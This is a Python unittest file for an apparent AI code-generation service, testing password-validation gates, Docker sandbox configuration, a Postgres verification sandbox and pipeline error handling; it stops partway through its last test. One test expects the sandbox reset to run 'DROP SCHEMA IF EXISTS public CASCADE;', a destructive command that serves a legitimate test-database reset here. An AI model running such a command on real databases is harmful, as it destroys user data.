"""Pruebas para static_gates (.kosmo/check.py), contenedor persistente y degradación de heurísticas."""
from __future__ import annotations

import asyncio
import json
import os
import sqlite3
import subprocess
import tempfile
import unittest
from pathlib import Path
from unittest.mock import AsyncMock, MagicMock, patch

from app.modules.codegen import alembic_templates, static_gates, verification_orchestrator
from app.modules.codegen.engine import resolve_workspace_session_id
from app.modules.codegen.events import error_event, status_event
from app.modules.codegen.schemas import CodegenArtifacts, CodegenTask, RuntimeHandle
from app.modules.codegen.service import CodegenService
from app.modules.codegen.strategies._container_runtime import build_persistent_container_config
from app.modules.codegen.strategies.container import ContainerStrategy
from app.modules.codegen.templates import verification_rules, write_workspace
from app.modules.codegen.verification import PostgresSandbox, SandboxVerifier


def _make_task(workspace: Path, *, spec_id: str | None = "spec-1") -> CodegenTask:
    return CodegenTask(
        user_id="user",
        access_token="",
        project_id="proj",
        project_name="TutorAcademico",
        spec_id=spec_id,
        spec_name="Gestión de Usuarios",
        level="full",
        retention="keep",
        sync_github=False,
        stack="fastapi-react",
        prompt="",
        provider="deepseek",
        model="deepseek-chat",
        api_keys={},
        repo_name=None,
        branch="main",
        workspace_dir=workspace,
    )


class StaticGatesAndCheckCliTests(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.workspace = Path(tmp.name)
        self.quality_dir = self.workspace / ".kosmo" / "specs" / "spec-1"
        self.quality_dir.mkdir(parents=True)
        (self.quality_dir / "quality.json").write_text(
            json.dumps({"has_auth": True, "security": {"enabled": True}}),
            encoding="utf-8",
        )
        self.backend = self.workspace / "src" / "backend" / "backend" / "gesti_n_de_usuarios"
        self.backend.mkdir(parents=True)
        (self.backend / "routes.py").write_text(
            '@router.post("/login")\ndef login(): pass\n', encoding="utf-8"
        )

    def test_password_gate_accepts_constr_annotated_and_login_when_create_validates(self) -> None:
        (self.backend / "schemas.py").write_text(
            "from typing import Annotated\n"
            "from pydantic import BaseModel, Field, constr\n\n"
            "class UserCreate(BaseModel):\n"
            "    email: str\n"
            "    password: constr(min_length=8)\n\n"
            "class AdminCreate(BaseModel):\n"
            "    password: Annotated[str, Field(min_length=10)]\n\n"
            "class LoginRequest(BaseModel):\n"
            "    email: str\n"
            "    password: str\n\n"
            "class UserUpdate(BaseModel):\n"
            "    password: str | None = None\n",
            encoding="utf-8",
        )
        self.assertEqual(static_gates.auth_contract_issues(self.workspace, "spec-1"), [])

    def test_password_gate_accepts_field_validator(self) -> None:
        (self.backend / "schemas.py").write_text(
            "from pydantic import BaseModel, field_validator\n\n"
            "class UserCreate(BaseModel):\n"
            "    password: str\n"
            "    @field_validator('password')\n"
            "    @classmethod\n"
            "    def validate_pwd(cls, v: str) -> str:\n"
            "        if len(v.strip()) < 8:\n"
            "            raise ValueError('min 8')\n"
            "        return v\n",
            encoding="utf-8",
        )
        self.assertEqual(static_gates.auth_contract_issues(self.workspace, "spec-1"), [])

    def test_password_gate_reports_line_class_and_exact_syntax(self) -> None:
        (self.backend / "schemas.py").write_text(
            "from pydantic import BaseModel\n"
            "class UserCreate(BaseModel):\n"
            "    password: str\n",
            encoding="utf-8",
        )
        issues = static_gates.auth_contract_issues(self.workspace, "spec-1")
        self.assertEqual(len(issues), 1)
        self.assertIn("schemas.py:3", issues[0])
        self.assertIn("clase UserCreate", issues[0])
        self.assertIn("Field(..., min_length=8)", issues[0])

    def test_ts_comment_stripping_preserves_https_urls(self) -> None:
        ts_path = Path("src/frontend/src/api/client.ts")
        src = (
            "// comentario con https://api.example.com\n"
            "const url = 'https://api.example.com'; // trailing\n"
            "const bad = headers['x-actor-rol'];\n"
        )
        scanned = static_gates.security_scan_text(ts_path, src)
        self.assertIn("https://api.example.com", scanned)
        self.assertIn("x-actor-rol", scanned)
        self.assertNotIn("comentario", scanned)

    def test_write_workspace_installs_standalone_check_cli_and_stage_schemas(self) -> None:
        task = _make_task(self.workspace)
        write_workspace(self.workspace, task, {"project": {}, "specs": {}})
        check_script = self.workspace / ".kosmo" / "check.py"
        meta_file = self.workspace / ".kosmo" / "spec_meta.json"
        self.assertTrue(check_script.exists())
        self.assertTrue(meta_file.exists())
        meta = json.loads(meta_file.read_text(encoding="utf-8"))
        self.assertEqual(meta["spec_id"], "spec-1")
        self.assertEqual(meta["module_slug"], "gesti_n_de_usuarios")

        # Invocar CLI en stage schemas sin errores
        exit_code = static_gates.main(["--workspace", str(self.workspace), "--stage", "schemas"])
        self.assertEqual(exit_code, 0)

    def test_remediation_prompt_targets_canonical_views_not_legacy_pages(self) -> None:
        task = _make_task(self.workspace)
        prompt = verification_orchestrator.build_remediation_prompt(
            task, ["Paridad API-Frontend violada"], attempt=1, max_attempts=2
        )
        self.assertIn("src/frontend/src/views/gesti_n_de_usuarios/", prompt)
        self.assertNotIn("src/frontend/src/pages/", prompt)
        self.assertIn(".kosmo/check.py", prompt)

    def test_resolve_workspace_session_id_matches_docker_workspace_dir(self) -> None:
        db_path = self.workspace / ".kosmo" / "opencode-home" / ".local" / "share" / "opencode" / "opencode.db"
        db_path.parent.mkdir(parents=True, exist_ok=True)
        with sqlite3.connect(str(db_path)) as conn:
            conn.execute("CREATE TABLE session (id TEXT PRIMARY KEY, directory TEXT, time_updated INTEGER)")
            conn.execute(
                "INSERT INTO session (id, directory, time_updated) VALUES (?, ?, ?)",
                ("ses_docker_123", "/workspace", 999999),
            )
        self.assertEqual(resolve_workspace_session_id(self.workspace), "ses_docker_123")


class PersistentRuntimeAndBatchVerifierTests(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.workspace = Path(tmp.name)

    def test_persistent_container_config_uses_bounded_sleep(self) -> None:
        task = _make_task(self.workspace, spec_id=None)
        task.timeout_minutes = 20
        cfg = build_persistent_container_config(
            task=task,
            image="kosmo-codegen-runner:latest",
            cpus=2.0,
            memory="2.5g",
            workspace_dir=self.workspace,
            is_dood=False,
        )
        self.assertEqual(cfg["entrypoint"], ["/bin/sh", "-lc"])
        self.assertEqual(cfg["command"], ["sleep 4500"])
        self.assertTrue(cfg["read_only"])
        self.assertEqual(cfg["cap_drop"], ["ALL"])

    def test_sandbox_verifier_batch_reuses_single_container(self) -> None:
        (self.workspace / "src" / "backend").mkdir(parents=True)
        task = _make_task(self.workspace, spec_id=None)
        verifier = SandboxVerifier(task, [])
        mock_container = MagicMock()
        mock_container.exec_run.return_value = MagicMock(exit_code=0, output=b"ok")
        mock_client = MagicMock()
        mock_client.containers.run.return_value = mock_container

        with (
            patch(
                "app.modules.codegen.verification.RuntimeEnvironment.get_docker_client",
                return_value=mock_client,
            ),
            verifier,
        ):
            ok1, _ = verifier.run_check("ruff backend", "src/backend", ["ruff", "check", "."])
            ok2, _ = verifier.run_check("import app", "src/backend", ["python", "-c", "pass"])

        self.assertTrue(ok1)
        self.assertTrue(ok2)
        mock_client.containers.run.assert_called_once()
        self.assertEqual(mock_container.exec_run.call_count, 2)
        mock_container.stop.assert_called_once()
        mock_container.remove.assert_called_once_with(force=True)

    def test_final_pass_treats_non_blocking_checks_as_warnings_when_runtime_passes(self) -> None:
        task = _make_task(self.workspace)
        (self.workspace / "src" / "backend" / "backend").mkdir(parents=True)
        (self.workspace / "src" / "backend" / "backend" / "__init__.py").write_text("", encoding="utf-8")
        (self.workspace / "src" / "backend" / "backend" / "main.py").write_text(
            "from fastapi import FastAPI\nfrom fastapi.middleware.cors import CORSMiddleware\n"
            "app = FastAPI()\napp.add_middleware(CORSMiddleware, allow_origins=['*'])\n"
            "@app.get('/health')\ndef health(): return {'status': 'ok'}\n",
            encoding="utf-8",
        )
        (self.workspace / "src" / "frontend" / "src" / "api").mkdir(parents=True)
        (self.workspace / "src" / "frontend" / "src" / "api" / "client.ts").write_text(
            "export const API = import.meta.env.VITE_API_URL ?? '/api';\n", encoding="utf-8"
        )
        # Missing custom route/UI parity -> triggers non_blocking_problems, NOT structural_problems
        non_blocking_out: list[str] = []
        mock_container = MagicMock()
        mock_container.exec_run.return_value = MagicMock(exit_code=0, output=b"ok")
        mock_client = MagicMock()
        mock_client.containers.run.return_value = mock_container

        with patch(
            "app.modules.codegen.verification.RuntimeEnvironment.get_docker_client",
            return_value=mock_client,
        ):
            fatal, _warnings = asyncio.run(
                verification_orchestrator.run_verification_and_collect_issues(
                    task,
                    include_e2e=False,
                    treat_non_blocking_as_warnings=True,
                    non_blocking_out=non_blocking_out,
                )
            )
        self.assertEqual(fatal, [])
        self.assertTrue(len(non_blocking_out) >= 1)

    def test_postgres_sandbox_creates_dev_and_verify_databases_and_resets_verify(self) -> None:
        task = _make_task(self.workspace, spec_id=None)
        pg = PostgresSandbox(task)
        mock_network = MagicMock()
        mock_container = MagicMock()
        mock_container.exec_run.return_value = MagicMock(exit_code=0, output=b"ok")
        mock_client = MagicMock()
        mock_client.networks.create.return_value = mock_network
        mock_client.containers.run.return_value = mock_container

        with patch(
            "app.modules.codegen.verification.RuntimeEnvironment.get_docker_client",
            return_value=mock_client,
        ):
            pg.start()
            self.assertIn("/kosmo_verify", pg.database_url)
            self.assertIn("/kosmo_dev", pg.dev_database_url)
            pg.reset_verify_database()
            pg.attach_container("runner-1")
            pg.close()

        mock_network.connect.assert_called_once_with("runner-1")
        exec_cmds = [call.args[0] for call in mock_container.exec_run.call_args_list]
        self.assertTrue(any("CREATE DATABASE kosmo_dev OWNER kosmo_dev;" in " ".join(cmd) for cmd in exec_cmds))
        self.assertTrue(any("DROP SCHEMA IF EXISTS public CASCADE;" in " ".join(cmd) for cmd in exec_cmds))

    def test_persistent_container_config_injects_extra_env_and_filters_forbidden(self) -> None:
        task = _make_task(self.workspace, spec_id=None)
        cfg = build_persistent_container_config(
            task=task,
            image="kosmo-codegen-runner:latest",
            cpus=2.0,
            memory="2.5g",
            workspace_dir=self.workspace,
            is_dood=False,
            extra_env={
                "KOSMO_POSTGRES_DEV_URL": "postgresql://postgres:postgres@pg:5432/kosmo_dev",
                "DATABASE_URL": "secret-should-be-filtered",
            },
        )
        self.assertEqual(
            cfg["environment"]["KOSMO_POSTGRES_DEV_URL"],
            "postgresql://postgres:postgres@pg:5432/kosmo_dev",
        )
        self.assertNotIn("DATABASE_URL", cfg["environment"])

    def test_container_strategy_attaches_shared_network_on_ensure(self) -> None:
        task = _make_task(self.workspace, spec_id=None)
        strategy = ContainerStrategy()
        handle = RuntimeHandle(workspace_dir=self.workspace, network_name="kosmo-verify-abc")
        mock_container = MagicMock(id="cid-1", short_id="cid1", attrs={})
        mock_network = MagicMock()
        mock_client = MagicMock()
        mock_client.containers.run.return_value = mock_container
        mock_client.networks.get.return_value = mock_network

        strategy._ensure_container(mock_client, handle, task)

        mock_client.networks.get.assert_called_once_with("kosmo-verify-abc")
        mock_network.connect.assert_called_once_with("cid-1")

    def test_run_stage_smoke_validates_dist_and_closed_commands(self) -> None:
        (self.workspace / "src" / "backend" / "backend").mkdir(parents=True)
        (self.workspace / "src" / "backend" / "backend" / "main.py").write_text("app = object()\n", encoding="utf-8")
        (self.workspace / "src" / "frontend").mkdir(parents=True)
        (self.workspace / "src" / "frontend" / "package.json").write_text('{"name":"demo"}\n', encoding="utf-8")

        missing_dist = static_gates.run_stage(self.workspace, stage="smoke")
        self.assertTrue(any("dist/index.html" in err for err in missing_dist["errors"]))

        dist = self.workspace / "src" / "frontend" / "dist"
        dist.mkdir(parents=True)
        (dist / "index.html").write_text("<div id='root'></div>", encoding="utf-8")
        with (
            patch("app.modules.codegen.static_gates.shutil.which", return_value="/usr/local/bin/bun"),
            patch(
                "app.modules.codegen.static_gates.subprocess.run",
                return_value=subprocess.CompletedProcess([], 0, "ok", ""),
            ) as run_mock,
        ):
            ok_smoke = static_gates.run_stage(self.workspace, stage="smoke")

        self.assertEqual(ok_smoke["errors"], [])
        self.assertEqual(run_mock.call_count, 2)

    def test_pipeline_never_blocks_delivery_after_exhausting_remediations(self) -> None:
        async def _run() -> None:
            task = _make_task(self.workspace)
            task.sync_github = True
            task.repo_name = "owner/repo"
            task.retention = "keep"
            task.access_token = "tok"
            service = CodegenService()
            handle = RuntimeHandle(workspace_dir=self.workspace)

            class _FakeStrategy:
                def provision(self, _task: CodegenTask) -> RuntimeHandle:
                    return handle

                async def execute(self, *_args, **_kwargs):
                    yield status_event("running", "ok")

                def collect(self, _handle: RuntimeHandle) -> CodegenArtifacts:
                    return CodegenArtifacts(files=["src/backend/backend/main.py"])

                def cleanup(self, *_args, **_kwargs) -> None:
                    return None

            with (
                patch.object(CodegenService, "_active_generation_tasks", {}),
                patch.object(CodegenService, "_project_locks", {}),
                patch.object(CodegenService, "_semaphore", asyncio.Semaphore(1)),
                patch.object(CodegenService, "_schedule_task_expiration"),
                patch.object(CodegenService, "_check_concurrency_and_lock_guards", return_value=None),
                patch.object(CodegenService, "_validate_generation_prerequisites"),
                patch("app.modules.codegen.telemetry_and_persistence.persist_generation_state_safely") as persist_mock,
                patch("app.modules.codegen.service.strategy_for", return_value=_FakeStrategy()),
                patch("app.modules.codegen.service.GitHubService") as gh_cls,
                patch("app.modules.codegen.service.write_deploy_files"),
                patch("app.modules.codegen.service.write_base_scaffold"),
                patch("app.modules.codegen.service.write_manifest") as manifest_mock,
                patch(
                    "app.modules.codegen.verification_orchestrator.run_verification_and_collect_issues",
                    new=AsyncMock(return_value=(["pytest backend: 1 failed"], ["warn-1"])),
                ),
            ):
                gh_cls.return_value.prepare_workspace_repo.return_value = False
                gh_cls.return_value.commit_and_push_workspace.return_value = {"commit_sha": "abc999"}
                await service._run_generation_pipeline(task)

            manifest_mock.assert_called_once()
            gh_cls.return_value.commit_and_push_workspace.assert_called_once()
            self.assertEqual(task.final_info["status"], "completed")
            self.assertIn("pytest backend: 1 failed", task.final_info["warnings"])
            self.assertEqual(task.event_log[-1]["kind"], "done")
            self.assertTrue(persist_mock.call_args.kwargs["generated"])
            self.assertIn("pytest backend: 1 failed", persist_mock.call_args.kwargs["warnings"])

        asyncio.run(_run())

    def test_auth_register_without_min_length_not_masked_by_auth_login(self) -> None:
        schemas_py = self.workspace / "auth_mod" / "schemas.py"
        schemas_py.parent.mkdir(parents=True)
        schemas_py.write_text(
            "from pydantic import BaseModel, Field\n\n"
            "class AuthLogin(BaseModel):\n"
            "    password: str = Field(..., min_length=8)\n\n"
            "class AuthRegister(BaseModel):\n"
            "    password: str\n",
            encoding="utf-8",
        )
        issue = static_gates.password_minimum_issue(self.workspace)
        self.assertIsNotNone(issue)
        self.assertIn("AuthRegister", issue or "")

    def test_alembic_templates_normalize_psycopg_driver_and_sort_imports(self) -> None:
        self.assertIn("postgresql+psycopg://", alembic_templates.DATABASE_PY)
        self.assertIn("postgresql+psycopg://", alembic_templates.ALEMBIC_ENV)
        self.assertLess(
            alembic_templates.SCRIPT_PY_MAKO.index("import sqlalchemy as sa"),
            alembic_templates.SCRIPT_PY_MAKO.index("from alembic import op"),
        )
        smoke = static_gates.backend_startup_health_and_cors_script()
        self.assertIn("postgresql+psycopg://", smoke)
        self.assertIn("urllib.error.HTTPError", smoke)

    def test_postgres_sandbox_rolls_back_on_start_failure(self) -> None:
        task = _make_task(self.workspace, spec_id=None)
        pg = PostgresSandbox(task)
        mock_network = MagicMock()
        mock_container = MagicMock()
        mock_client = MagicMock()
        mock_client.networks.create.return_value = mock_network
        mock_client.containers.run.return_value = mock_container
        mock_container.exec_run.side_effect = RuntimeError("pg failed")

        with (
            patch(
                "app.modules.codegen.verification.RuntimeEnvironment.get_docker_client",
                return_value=mock_client,
            ),
            self.assertRaises(RuntimeError),
        ):
            pg.start()

        mock_container.remove.assert_called_once_with(force=True)
        mock_network.remove.assert_called_once()
        self.assertIsNone(pg.network)
        self.assertIsNone(pg.container)

    def test_reap_orphans_cleans_docker_containers_and_networks_without_workspace_root(self) -> None:
        missing_root = self.workspace / "does_not_exist"
        mock_container = MagicMock(id="cont-123456789012")
        mock_network = MagicMock(id="net-123456789012", name="kosmo-verify-abc")
        mock_client = MagicMock()
        mock_client.containers.list.return_value = [mock_container]
        mock_client.networks.list.return_value = [mock_network]

        with (
            patch("app.modules.codegen.telemetry_and_persistence.settings.generated_code_root", str(missing_root)),
            patch(
                "app.modules.codegen.telemetry_and_persistence.RuntimeEnvironment.get_docker_client",
                return_value=mock_client,
            ),
        ):
            CodegenService.cleanup_orphaned_generation_processes()

        mock_container.remove.assert_called_once_with(force=True)
        mock_network.remove.assert_called_once()

    def test_pipeline_stops_on_remediation_terminal_error_and_prunes_draft_migrations(self) -> None:
        async def _run() -> None:
            task = _make_task(self.workspace)
            versions = self.workspace / "src" / "backend" / "migrations" / "versions"
            versions.mkdir(parents=True)
            baseline = versions / "0001_spec1.py"
            baseline.write_text("# baseline\n", encoding="utf-8")
            service = CodegenService()
            handle = RuntimeHandle(workspace_dir=self.workspace)
            call_count = {"exec": 0}

            class _FakeStrategy:
                def provision(self, _task: CodegenTask) -> RuntimeHandle:
                    return handle

                async def execute(self, *_args, prompt_override=None, **_kwargs):
                    call_count["exec"] += 1
                    if prompt_override is None:
                        yield status_event("running", "initial")
                    else:
                        (versions / "0002_draft.py").write_text("# draft\n", encoding="utf-8")
                        yield error_event("insufficient_balance", "Saldo insuficiente")

                def collect(self, _handle: RuntimeHandle) -> CodegenArtifacts:
                    return CodegenArtifacts()

                def cleanup(self, *_args, **_kwargs) -> None:
                    return None

            with (
                patch.object(CodegenService, "_active_generation_tasks", {}),
                patch.object(CodegenService, "_project_locks", {}),
                patch.object(CodegenService, "_semaphore", asyncio.Semaphore(1)),
                patch.object(CodegenService, "_schedule_task_expiration"),
                patch.object(CodegenService, "_check_concurrency_and_lock_guards", return_value=None),
                patch.object(CodegenService, "_validate_generation_prerequisites"),
                patch("app.modules.codegen.telemetry_and_persistence.persist_generation_state_safely") as persist_mock,
                patch("app.modules.codegen.service.strategy_for", return_value=_FakeStrategy()),
                patch("app.modules.codegen.service.write_deploy_files"),
                patch("app.modules.codegen.service.write_base_scaffold"),
                patch("app.modules.codegen.service.write_manifest") as manifest_mock,
                patch(
                    "app.modules.codegen.verification_orchestrator.run_verification_and_collect_issues",
                    new=AsyncMock(return_value=(["pytest failed"], [])),
                ),
            ):
                await service._run_generation_pipeline(task)

            self.assertEqual(call_count["exec"], 2)
            manifest_mock.assert_not_called()
            self.assertEqual(task.final_info["status"], "insufficient_balance")
            self.assertFalse(persist_mock.call_args.kwargs["generated"])
            self.assertEqual(persist_mock.call_args.kwargs["status"], "insufficient_balance")
            self.assertTrue(baseline.exists())

        asyncio.run(_run())

    def test_remove_draft_migrations_keeps_baseline_only(self) -> None:
        versions = self.workspace / "src" / "backend" / "migrations" / "versions"
        versions.mkdir(parents=True)
        keep = versions / "0001_spec1.py"
        draft = versions / "0002_draft.py"
        keep.write_text("ok", encoding="utf-8")
        draft.write_text("draft", encoding="utf-8")
        from app.modules.codegen import workspace_git

        workspace_git.remove_draft_migrations(self.workspace, {"0001_spec1.py"})
        self.assertTrue(keep.exists())
        self.assertFalse(draft.exists())

    def test_cancel_closes_active_verifier_and_kills_process_once(self) -> None:
        service = CodegenService()
        task = _make_task(self.workspace)
        mock_proc = MagicMock()
        task.process = mock_proc
        mock_verifier = MagicMock()
        with (
            patch.object(CodegenService, "_active_generation_tasks", {task.run_id: task}),
            patch.object(CodegenService, "_active_verifiers", {task.run_id: mock_verifier}),
            patch("app.modules.codegen.telemetry_and_persistence.persist_generation_state_safely"),
        ):
            service.cancel_generation(task.run_id)
        mock_proc.kill.assert_called_once()
        mock_verifier.close.assert_called_once()

    def test_container_execute_captures_non_json_stderr_tail_for_diagnostics(self) -> None:
        async def _run() -> None:
            task = _make_task(self.workspace, spec_id=None)
            strategy = ContainerStrategy()
            handle = RuntimeHandle(workspace_dir=self.workspace, container_id="cid-1")
            mock_container = MagicMock(id="cid-1", short_id="cid1")
            mock_container.status = "running"
            mock_client = MagicMock()
            mock_client.containers.get.return_value = mock_container
            mock_client.api.exec_create.return_value = {"Id": "exec-1"}
            mock_client.api.exec_start.return_value = [b"Error: unauthorized api key\n"]
            mock_client.api.exec_inspect.return_value = {"ExitCode": 1}
            events = []
            from app.modules.codegen.parsers import OpenCodeEventParser

            mock_engine = MagicMock()
            mock_engine.parser = OpenCodeEventParser()

            with (
                patch(
                    "app.modules.codegen.strategies.container.RuntimeEnvironment.get_docker_client",
                    return_value=mock_client,
                ),
                patch("app.modules.codegen.strategies.container.OpenCodeEngine.prepare"),
                patch(
                    "app.modules.codegen.strategies.container.OpenCodeEngine._inspect_opencode_diagnostic",
                    return_value=("invalid_api_key", "bad key"),
                ) as diag_mock,
            ):
                async for ev in strategy.execute(handle, mock_engine, task):
                    events.append(ev)
            diag_mock.assert_called_once()
            self.assertEqual(diag_mock.call_args.args[2], ["Error: unauthorized api key"])
            self.assertEqual(events[-1].kind, "error")
            self.assertEqual(events[-1].payload["code"], "invalid_api_key")

        asyncio.run(_run())

    def test_verification_rules_use_valid_skills_and_static_lint_allowlist(self) -> None:
        full_rules = verification_rules("full")
        self.assertIn("frontend-design", full_rules)
        self.assertIn("backend-security", full_rules)
        self.assertNotIn("minimalist-ui", full_rules)
        self.assertNotIn("high-end-visual-design", full_rules)
        lint_rules = verification_rules("static-lint")
        self.assertIn("Only linters/static checks are allowed", lint_rules)
        self.assertIn("Do NOT run `uv sync`", lint_rules)
        self.assertIn("ruff check .", lint_rules)
        self.assertNotIn(".kosmo/check.py --stage smoke", lint_rules)


class CodegenAuditRegressionsTests(unittest.TestCase):
    def setUp(self) -> None:
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self.workspace = Path(self._tmp.name)

    def test_parser_and_stream_handle_transient_errors_without_aborting_recovery(self) -> None:
        from app.modules.codegen.events import event as codegen_event
        from app.modules.codegen.parsers import OpenCodeEventParser

        parser = OpenCodeEventParser()
        parsed_api_err = list(
            parser.parse_line(
                json.dumps(
                    {
                        "type": "error",
                        "sessionID": "ses_1",
                        "error": {
                            "name": "APIError",
                            "data": {"message": "Insufficient Balance", "statusCode": 402},
                        },
                    }
                )
            )
        )
        self.assertEqual(parsed_api_err[0].kind, "session")
        self.assertEqual(parsed_api_err[1].kind, "error")
        self.assertTrue(parsed_api_err[1].payload.get("transient"))
        self.assertEqual(parsed_api_err[1].payload.get("status_code"), 402)

        service = CodegenService()

        class _RecoveredStrategy:
            async def execute(self, *_args, **_kwargs):
                yield error_event("agent_error", "temporary rate limit", transient=True)
                yield codegen_event("file_written", path="src/backend/backend/main.py")
                yield codegen_event("text", text="Completado")

        async def _run_recovered():
            task = _make_task(self.workspace, spec_id=None)
            err = await service._consume_execution_stream(
                RuntimeHandle(workspace_dir=self.workspace), MagicMock(), task, _RecoveredStrategy()
            )
            self.assertIsNone(err)
            self.assertFalse(any(e["kind"] == "error" for e in task.event_log))

        class _UnrecoveredBalanceStrategy:
            async def execute(self, *_args, **_kwargs):
                yield parsed_api_err[1]

        async def _run_balance():
            task = _make_task(self.workspace, spec_id=None)
            err = await service._consume_execution_stream(
                RuntimeHandle(workspace_dir=self.workspace),
                MagicMock(),
                task,
                _UnrecoveredBalanceStrategy(),
            )
            self.assertIsNotNone(err)
            self.assertEqual(err["code"], "insufficient_balance")
            self.assertEqual(task.event_log[-1]["kind"], "error")
            self.assertEqual(task.event_log[-1]["payload"]["code"], "insufficient_balance")

        asyncio.run(_run_recovered())
        asyncio.run(_run_balance())

    def test_diagnostic_avoids_402_substring_false_positive_and_detects_openai_401(self) -> None:
        from app.modules.codegen.engine import OpenCodeEngine

        code, _msg = OpenCodeEngine._inspect_opencode_diagnostic(
            self.workspace, 1, ["INFO step finished duration=1402ms port=5402"]
        )
        self.assertEqual(code, "agent_error")

        code401, _ = OpenCodeEngine._inspect_opencode_diagnostic(
            self.workspace, 1, ["Error: Incorrect API key provided: sk-bad"]
        )
        self.assertEqual(code401, "invalid_api_key")

    def test_scaffold_aliases_and_tailwind_v4_preservation(self) -> None:
        from app.modules.codegen.templates import write_base_scaffold

        task = _make_task(self.workspace, spec_id=None)
        write_base_scaffold(self.workspace, task)
        vite_cfg = (self.workspace / "src" / "frontend" / "vite.config.ts").read_text(encoding="utf-8")
        tsconfig = json.loads(
            (self.workspace / "src" / "frontend" / "tsconfig.json").read_text(encoding="utf-8")
        )
        self.assertIn("'@':", vite_cfg)
        self.assertEqual(tsconfig["compilerOptions"]["paths"]["@/*"], ["./src/*"])

        # Nuevo workspace con Tailwind v4 (@tailwindcss/vite) no debe recibir postcss/tailwind v3.
        tw4_ws = self.workspace / "tw4"
        fe = tw4_ws / "src" / "frontend"
        fe.mkdir(parents=True)
        (fe / "package.json").write_text(
            json.dumps({"devDependencies": {"@tailwindcss/vite": "^4.0.0"}}), encoding="utf-8"
        )
        tw4_task = _make_task(tw4_ws, spec_id=None)
        write_base_scaffold(tw4_ws, tw4_task)
        self.assertFalse((fe / "postcss.config.js").exists())
        self.assertFalse((fe / "tailwind.config.js").exists())

    def test_write_workspace_scopes_manifest_and_renders_ui_section(self) -> None:
        from app.modules.codegen.technical_requirements import render_markdown
        from app.modules.codegen.templates import write_workspace

        tech1 = {
            "module": "auth",
            "requirements": [],
            "quality": {"has_ui": True, "e2e": {"required": True, "flows": ["login"]}},
            "ui": {"routes": ["/login"], "flows": [{"id": "login", "read_only": True, "steps": [{"action": "goto", "path": "/login"}]}]},
        }
        tech2 = {
            "module": "reports",
            "requirements": [],
            "quality": {"has_ui": False, "e2e": {"required": False, "flows": []}},
        }
        rendered = render_markdown(tech1)
        self.assertIn("## Interfaz y flujos E2E", rendered)
        self.assertIn("/login", rendered)
        self.assertIn("[read_only]", rendered)

        task = _make_task(self.workspace, spec_id="spec-2")
        task.specs = [
            {"id": "spec-1", "name": "Auth", "dependencies": []},
            {"id": "spec-2", "name": "Reports", "dependencies": []},
        ]
        task.documents = {
            "project": {},
            "specs": {
                "spec-1": {"technical_requirements": json.dumps(tech1)},
                "spec-2": {
                    "technical_requirements": json.dumps(tech2),
                    "tasks": "bad tasks",
                    "tasks_valid": False,
                },
            },
        }
        write_workspace(self.workspace, task, task.documents)
        self.assertFalse((self.workspace / ".kosmo" / "e2e" / "manifest.json").exists())
        self.assertFalse((self.workspace / ".kosmo" / "e2e" / "run-real.sh").exists())
        self.assertFalse((self.workspace / "specs" / "spec-2" / "tasks.md").exists())

        # Para spec-1 sí se crea run-real.sh normalizando postgresql+psycopg://
        task.spec_id = "spec-1"
        task.spec_name = "Auth"
        write_workspace(self.workspace, task, task.documents)
        real_sh = (self.workspace / ".kosmo" / "e2e" / "run-real.sh").read_text(encoding="utf-8")
        self.assertIn("postgresql+psycopg://", real_sh)

    def test_static_gates_regexes_smoke_and_parity_accuracy(self) -> None:
        # 1. _find_test con return type annotation y def anidado
        py_tests = {
            "test_sample.py": (
                "def test_req_01_positivo(client: object) -> None:\n"
                "    def _helper():\n"
                "        return 1\n"
                "    assert _helper() == 1\n"
            )
        }
        self.assertEqual(static_gates._find_test("test_req_01_positivo", py_tests), (True, True))

        # 2. deploy_contract_fatal ignora *.test.tsx y comentarios
        fe_src = self.workspace / "src" / "frontend" / "src"
        (fe_src / "api").mkdir(parents=True)
        (fe_src / "api" / "client.ts").write_text(
            "// Example: http://localhost:8000\nexport const BASE = import.meta.env.VITE_API_URL ?? '/api';\n",
            encoding="utf-8",
        )
        (fe_src / "App.test.tsx").write_text(
            "const url = 'http://localhost:8000/test';\n", encoding="utf-8"
        )
        self.assertFalse(
            any("localhost" in v for v in static_gates.deploy_contract_fatal(self.workspace))
        )

        # 3. _singularize_entity y playwright /api JSON mock
        self.assertEqual(static_gates._singularize_entity("categories"), "category")
        self.assertEqual(static_gates._singularize_entity("batches"), "batch")
        self.assertEqual(static_gates._singularize_entity("statuses"), "status")
        self.assertIn("url.pathname.startsWith('/api')", static_gates.frontend_dist_browser_check_script())

    def test_verification_checks_level_gating_and_conditional_eslint(self) -> None:
        fe = self.workspace / "src" / "frontend"
        fe.mkdir(parents=True)
        (fe / "package.json").write_text(json.dumps({"scripts": {"build": "vite build"}}), encoding="utf-8")
        be = self.workspace / "src" / "backend"
        be.mkdir(parents=True)
        (be / "alembic.ini").write_text("[alembic]\n", encoding="utf-8")

        lint_checks = [c[0] for c in verification_orchestrator.verification_checks(self.workspace, "static-lint")]
        self.assertEqual(lint_checks, ["ruff backend", "tsc frontend"])

        full_checks = [c[0] for c in verification_orchestrator.verification_checks(self.workspace, "full")]
        self.assertNotIn("eslint frontend", full_checks)
        self.assertGreater(full_checks.index("smoke backend"), full_checks.index("migrations sqlite"))
        with patch("app.core.config.settings.codegen_db_engine", "postgres"):
            pg_checks = [c[0] for c in verification_orchestrator.verification_checks(self.workspace, "full")]
            self.assertGreater(pg_checks.index("smoke backend"), pg_checks.index("migrations postgres"))

    def test_cancel_notifies_subscribers_and_resolve_slot_cold_start(self) -> None:
        service = CodegenService()
        task = _make_task(self.workspace)
        task.publish_only = True
        queue: asyncio.Queue = asyncio.Queue()
        task.subscribers.add(queue)
        with (
            patch.object(CodegenService, "_active_generation_tasks", {task.run_id: task}),
            patch("app.modules.codegen.telemetry_and_persistence.persist_generation_state_safely") as persist,
        ):
            service.cancel_generation(task.run_id)
        persist.assert_not_called()
        ev = queue.get_nowait()
        self.assertIsNotNone(ev)
        self.assertEqual(ev.payload["code"], "cancelled")
        self.assertIsNone(queue.get_nowait())

        from app.modules.codegen import technical_planning

        with (
            patch("app.modules.codegen.technical_planning.AgentConfigService") as cfg,
            patch("app.modules.codegen.technical_planning.models_for", return_value=[]),
            patch("app.modules.codegen.technical_planning.default_model_for", return_value=""),
        ):
            cfg.return_value.get_or_default.return_value = {"code": {"provider": "anthropic", "model": ""}}
